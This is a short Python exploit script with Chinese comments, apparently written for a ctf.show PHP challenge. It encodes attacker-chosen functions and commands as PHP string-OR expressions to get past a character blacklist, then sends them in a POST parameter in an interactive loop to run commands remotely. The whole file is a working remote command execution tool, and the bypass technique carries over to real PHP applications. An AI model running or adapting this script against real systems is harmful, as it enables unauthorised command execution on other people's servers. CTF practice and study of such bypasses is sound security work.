import requests
import urllib
from sys import *
import os
 #不是直接运行，终端打开输入python 远程命令执行攻击脚本.py 加上uri链接
 #需要提前用    生成可用字符映射表  （php或者py都可以）生成可用字符映射表.txt
# os.system("php 生成可用字符映射表.php")  # 没有将php写入环境变量需手动运行
if (len(argv) != 2):
    print("=" * 50)
    print('USER：python exp.py <url>')
    print("eg：  python exp.py http://ctf.show/")
    print("=" * 50)
    exit(0)
url = argv[1]
 
 
def action(arg):
    s1 = ""
    s2 = ""
    for i in arg:
        f = open("可用字符映射表.txt", "r")  # 这里替换成你自己生成的可用字符文件位置
        while True:
            t = f.readline()
            if t == "":
                break
            if t[0] == i:
                # print(i)
                s1 += t[2:5]
                s2 += t[6:9]
                break
        f.close()
    output = "(\"" + s1 + "\"|\"" + s2 + "\")"
    return (output)
 
 
while True:
    param = action(input("\n[+] your function：")) + action(input("[+] your command："))
    data = {
        'c': urllib.parse.unquote(param)  # 实际题目请求的参数名，这里是c
    }
    r = requests.post(url, data=data, verify=False)
    print("\n[*] result:\n" + r.text)
